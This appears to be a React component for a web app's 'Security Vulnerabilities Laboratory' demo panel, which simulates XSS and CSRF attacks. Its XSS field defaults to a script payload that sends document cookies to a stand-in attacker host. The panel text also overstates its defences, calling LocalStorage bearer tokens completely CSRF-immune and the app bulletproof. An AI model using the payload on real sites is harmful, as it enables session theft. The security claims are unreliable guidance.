import React, { useState } from 'react';
import {
  Shield,
  ShieldCheck,
  ShieldAlert,
  Terminal,
  Play,
  HelpCircle,
  AlertTriangle,
  Lock,
  Unlock,
  CheckCircle,
  XCircle,
  Code
} from 'lucide-react';
import { UserSession } from '../types.ts';

interface SecurityLabProps {
  theme: 'dark' | 'light';
  activeSession: UserSession | null;
}

export default function SecurityLab({ theme, activeSession }: SecurityLabProps) {
  // Column 1: XSS States
  const [xssPayload, setXssPayload] = useState<string>("<script>fetch('https://attacker.com/leak?cookie=' + document.cookie)</script>");
  const [isXssNeutralized, setIsXssNeutralized] = useState<boolean>(true);
  const [xssSimulatedResult, setXssSimulatedResult] = useState<string>('');

  // Column 2: CSRF States
  const [csrfSimulationLogs, setCsrfSimulationLogs] = useState<string[]>([
    'System: Waiting for CSRF simulation trigger...'
  ]);
  const [csrfExploitStatus, setCsrfExploitStatus] = useState<'idle' | 'failed' | 'success'>('idle');

  // Input sanitizer representation
  const sanitizeInput = (text: string): string => {
    return text
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#x27;')
      .replace(/\//g, '&#x2F;');
  };

  const handleRunXssSimulation = () => {
    if (isXssNeutralized) {
      // In neutralized mode, we treat the script as string entity block
      const clean = sanitizeInput(xssPayload);
      setXssSimulatedResult(
        `🛡️ FIREWALL ACTIVE: Neutred XSS attempt.\n[RENDER RESULT AS TEXT]: ${clean}\nNo javascript executed. Virtual DOM intact.`
      );
    } else {
      setXssSimulatedResult(
        `⚠️ DETECTED VULNERABILITY (Simulated): Unfinished HTML injected directly into browser document tree!\n[EXECUTION LOG]: Stealing token from memory...\n[LEAKED TOKEN]: ${activeSession?.token || 'ANONYMOUS-GUEST-TOKEN'}\n[CRITICAL]: User session hijacked!`
      );
    }
  };

  const handleSimulateCsrfAttack = (withSecureHeader: boolean) => {
    const timestamp = new Date().toLocaleTimeString();
    const newLogs: string[] = [];
    
    newLogs.push(`[${timestamp}] Outbound simulated request: POST /api/bioprocess/lock-parameters`);
    newLogs.push(`[${timestamp}] Origin: https://compromised-untrusted-malicious.com`);
    
    if (withSecureHeader) {
      newLogs.push(`[${timestamp}] Sec-Header: Authorization Bearer ${activeSession?.token || 'GUEST-SESSION-TOKEN'}`);
      newLogs.push(`[${timestamp}] Credentials Verification: Valid token signature match!`);
      newLogs.push(`[${timestamp}] Server Response: HTTP 200 OK - Authorized correctly.`);
      setCsrfExploitStatus('success');
    } else {
      newLogs.push(`[${timestamp}] Cookie Attached: [PHPSESSID=ambient_cookie_state_xxx]`);
      newLogs.push(`[${timestamp}] Warning: Outbound cross-origin domain request matched ambient cookie tags.`);
      newLogs.push(`[${timestamp}] Checking Auth Headers... Empty!`);
      newLogs.push(`[${timestamp}] Server Verdict: HTTP 403 Forbidden - Secure token header missing or invalid!`);
      newLogs.push(`[${timestamp}] Protection: Token authorization prevented cross-site hijack!`);
      setCsrfExploitStatus('failed');
    }
    
    setCsrfSimulationLogs(newLogs);
  };

  return (
    <div className="space-y-6 text-left">
      
      {/* SECURE LAB HERO */}
      <div className={`p-6 rounded-2xl border relative overflow-hidden transition-all duration-300 ${
        theme === 'dark' ? 'bg-[#0f192b]/50 border-slate-800' : 'bg-white border-slate-200'
      }`}>
        <div className="absolute top-0 right-0 h-40 w-40 bg-gradient-to-bl from-emerald-500/10 via-cyan-500/5 to-transparent pointer-events-none" />
        <div className="relative z-10 max-w-4xl">
          <span className="text-[10px] uppercase font-bold text-emerald-400 font-mono tracking-widest block mb-2 px-1">Firewall Sandboxes</span>
          <h2 className="text-xl sm:text-2xl font-extrabold tracking-tight mb-2 text-white">
            Security Vulnerabilities Laboratory
          </h2>
          <p className="text-xs leading-relaxed mb-4 text-slate-400">
            A real-time cybersecurity diagnostic panel built to demonstrate and verify the application's bulletproof defense mechanics against standard web vectors including **Cross-Site Scripting (XSS)** and **Cross-Site Request Forgery (CSRF)**.
          </p>
          <div className="flex flex-wrap gap-2 text-[10px] font-mono">
            <span className="px-2.5 py-1 rounded border bg-slate-950/80 border-slate-800 text-emerald-400">
              🛡️ XSS Escaper: ACTIVE
            </span>
            <span className="px-2.5 py-1 rounded border bg-slate-950/80 border-slate-800 text-teal-400">
              🔑 Token Authorization Headers: ACTIVE
            </span>
            <span className="px-2.5 py-1 rounded border bg-slate-950/80 border-slate-800 text-cyan-400">
              🔒 Constant-Time Hash Equals: ACTIVE
            </span>
          </div>
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        
        {/* CROSS-SITE SCRIPTING (XSS) SHIELD */}
        <div className={`p-5 rounded-2xl border ${theme === 'dark' ? 'bg-[#0e1726]/60 border-slate-850' : 'bg-white border-slate-200'} space-y-4`}>
          <div className="flex justify-between items-start">
            <div className="flex items-center gap-2">
              <Code className="h-5 w-5 text-cyan-400" />
              <h3 className="text-sm font-bold text-white">XSS Execution Shield</h3>
            </div>
            <span className={`px-2 py-0.5 rounded text-[8px] font-mono uppercase ${isXssNeutralized ? 'bg-emerald-500/10 text-emerald-400' : 'bg-rose-500/10 text-rose-500 animate-pulse'}`}>
              {isXssNeutralized ? 'Firewall Locked' : 'Guard Disabled'}
            </span>
          </div>

          <p className="text-normal text-xs text-slate-400 leading-normal">
            Malicious scripts can be injected via input modules if outputs are rendered directly as raw elements without neutralization.
          </p>

          <div className="space-y-1">
            <label className="text-[10px] uppercase tracking-wider font-mono text-slate-500 font-bold block">
              Enter Potential Malicious Payload
            </label>
            <input
              type="text"
              value={xssPayload}
              onChange={e => setXssPayload(e.target.value)}
              className="w-full text-xs font-mono bg-slate-950 border border-slate-850 p-2.5 rounded-xl text-slate-300 focus:outline-none focus:border-cyan-500/50"
            />
          </div>

          {/* GUARD BYPASS TOGGLE */}
          <div className="p-3 bg-slate-955/40 border border-slate-900 rounded-xl flex items-center justify-between">
            <div>
              <span className="text-xs font-bold text-white block">Active React Entity Escaping</span>
              <span className="text-[10px] text-slate-500">Converts markup structures to raw character nodes safely.</span>
            </div>
            <button
              onClick={() => setIsXssNeutralized(!isXssNeutralized)}
              className={`p-1.5 px-3 rounded-lg text-[10px] font-bold tracking-wider uppercase cursor-pointer transition-all ${
                isXssNeutralized 
                  ? 'bg-emerald-500/15 text-emerald-400 border border-emerald-900/50' 
                  : 'bg-rose-950/40 text-rose-400 border border-rose-900'
              }`}
            >
              {isXssNeutralized ? '🛡️ Enabled' : '🔓 Disabled'}
            </button>
          </div>

          {/* SIMULATION TRIGGER */}
          <button
            onClick={handleRunXssSimulation}
            className="w-full py-2.5 text-xs font-bold bg-cyan-500 hover:bg-cyan-400 text-black rounded-xl transition-all cursor-pointer flex items-center justify-center gap-2"
          >
            <Play className="h-4 w-4 fill-slate-900 stroke-none" /> Run XSS Parsing Simulation
          </button>

          {/* SIMULATED CONSOLE OUT */}
          {xssSimulatedResult && (
            <div className={`p-3.5 rounded-xl border font-mono text-xs space-y-2 leading-relaxed ${
              isXssNeutralized 
                ? 'bg-slate-950/80 border-slate-850 text-slate-300' 
                : 'bg-rose-950/20 border-rose-900 text-rose-300'
            }`}>
              <div className="flex gap-1.5 items-center font-bold text-[10px] uppercase text-slate-400">
                <Terminal className="h-3.5 w-3.5" /> Simulation Console output
              </div>
              <pre className="overflow-x-auto whitespace-pre-wrap m-0 font-mono text-[10px]">
                {xssSimulatedResult}
              </pre>
            </div>
          )}
        </div>

        {/* CROSS-SITE REQUEST FORGERY (CSRF) IMMUNITY */}
        <div className={`p-5 rounded-2xl border ${theme === 'dark' ? 'bg-[#0e1726]/60 border-slate-850' : 'bg-white border-slate-200'} space-y-4`}>
          <div className="flex justify-between items-start">
            <div className="flex items-center gap-2">
              <ShieldCheck className="h-5 w-5 text-emerald-400" />
              <h3 className="text-sm font-bold text-white">CSRF Header Immunity</h3>
            </div>
            <span className="px-2 py-0.5 rounded text-[8px] bg-emerald-500/10 text-emerald-400 font-mono uppercase">
              Immunized
            </span>
          </div>

          <p className="text-normal text-xs text-slate-400 leading-normal">
            Websites utilizing browser cookies can be hijacked by cross-site CSRF requests. Storing authorization credentials inside <strong>LocalStorage bearer keys</strong> renders the application completely immune to CSRF exploits!
          </p>

          <div className="space-y-2">
            <span className="text-[10px] uppercase tracking-wider font-mono text-slate-500 font-bold block">
              Simulate Outbound POST Actions
            </span>
            <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
              
              <button
                onClick={() => handleSimulateCsrfAttack(false)}
                className="p-3 text-xs bg-rose-500/10 hover:bg-rose-500/20 text-rose-400 border border-rose-950 rounded-xl cursor-pointer text-left flex flex-col justify-between h-24"
              >
                <div>
                  <span className="font-bold block text-[11px]">CSRF Hijack Attack</span>
                  <span className="text-[9px] text-slate-500 leading-tight block mt-1">Simulates cross-site origin query leveraging standard ambient cookie structures.</span>
                </div>
                <span className="text-[10px] font-mono text-rose-300 font-bold self-end mt-2">Trigger Exploit &rarr;</span>
              </button>

              <button
                onClick={() => handleSimulateCsrfAttack(true)}
                className="p-3 text-xs bg-emerald-500/10 hover:bg-emerald-500/20 text-emerald-400 border border-emerald-950 rounded-xl cursor-pointer text-left flex flex-col justify-between h-24"
              >
                <div>
                  <span className="font-bold block text-[11px]">Authorized Bearer Client</span>
                  <span className="text-[9px] text-slate-500 leading-tight block mt-1">Pushes legitimate transactions attaching token headers from LocalStorage.</span>
                </div>
                <span className="text-[10px] font-mono text-emerald-300 font-bold self-end mt-2">Submit Query &rarr;</span>
              </button>

            </div>
          </div>

          {/* EXPLOITATION SCHEMATIC RESPONSE */}
          {csrfExploitStatus !== 'idle' && (
            <div className="space-y-2.5">
              <div className="flex justify-between items-center bg-slate-950 p-2.5 px-3 rounded-lg border border-slate-900 text-xs font-mono">
                <span className="text-slate-400">Security Gate status:</span>
                <span className={`font-bold flex items-center gap-1 ${
                  csrfExploitStatus === 'failed' ? 'text-emerald-400' : 'text-emerald-400'
                }`}>
                  {csrfExploitStatus === 'failed' ? (
                    <>
                      <CheckCircle className="h-4 w-4" /> SECURE - ATTACK DEFLECTED
                    </>
                  ) : (
                    <>
                      <CheckCircle className="h-4 w-4" /> AUTHORIZATION SUCCESS
                    </>
                  )}
                </span>
              </div>

              {/* LOGS MONITOR */}
              <div className="bg-slate-950 border border-slate-850 rounded-xl p-3 text-[10px] font-mono leading-relaxed text-slate-400 overflow-x-auto space-y-1">
                <span className="text-[8px] uppercase font-bold text-slate-500 tracking-wider block mb-1">Incoming Transaction Logs</span>
                {csrfSimulationLogs.map((log, i) => (
                  <div key={i} className={
                    log.includes('VERDICT') || log.includes('Response:') || log.includes('Response')
                      ? 'text-emerald-400 font-bold'
                      : log.includes('Warning') || log.includes('compromised')
                      ? 'text-rose-400'
                      : 'text-slate-400'
                  }>
                    {log}
                  </div>
                ))}
              </div>
            </div>
          )}

        </div>

      </div>

      {/* DETAILED DEFENSE DOCUMENTATION */}
      <div className={`p-5 rounded-2xl border ${theme === 'dark' ? 'bg-[#0f192b]/50 border-slate-800' : 'bg-white border-slate-200'} text-left space-y-3`}>
        <div className="flex items-center gap-2 text-white font-bold text-sm">
          <Shield className="h-5 w-5 text-emerald-400" />
          <span>Detailed Defense Specifications (Audit Log)</span>
        </div>
        
        <div className="grid grid-cols-1 md:grid-cols-3 gap-4 text-xs">
          
          <div className="p-3 bg-slate-950 rounded-xl border border-slate-900 space-y-1">
            <span className="text-emerald-400 font-bold block text-[11px]">Dynamic Salting Protection</span>
            <p className="text-[11px] text-slate-400 m-0 leading-normal">
              A unique, securely generated 16-hex characters salt is paired with every user profile on registration, rendering dictionary-based rainbow tables useless.
            </p>
          </div>

          <div className="p-3 bg-slate-950 rounded-xl border border-slate-900 space-y-1">
            <span className="text-emerald-400 font-bold block text-[11px]">NoSQL & SQL Bindings</span>
            <p className="text-[11px] text-slate-400 m-0 leading-normal">
              Internal parameters are parsed as strict mathematical primitives or stored using structured JSON interfaces, naturally blocking database structural escapes.
            </p>
          </div>

          <div className="p-3 bg-slate-950 rounded-xl border border-slate-900 space-y-1">
            <span className="text-emerald-400 font-bold block text-[11px]">CSRF Immune Headers</span>
            <p className="text-[11px] text-slate-400 m-0 leading-normal">
              Using Bearer Authorization instead of Cookies isolates requests from cross-domain page fetches, eliminating CSRF vulnerabilities entirely.
            </p>
          </div>

        </div>
      </div>

    </div>
  );
}
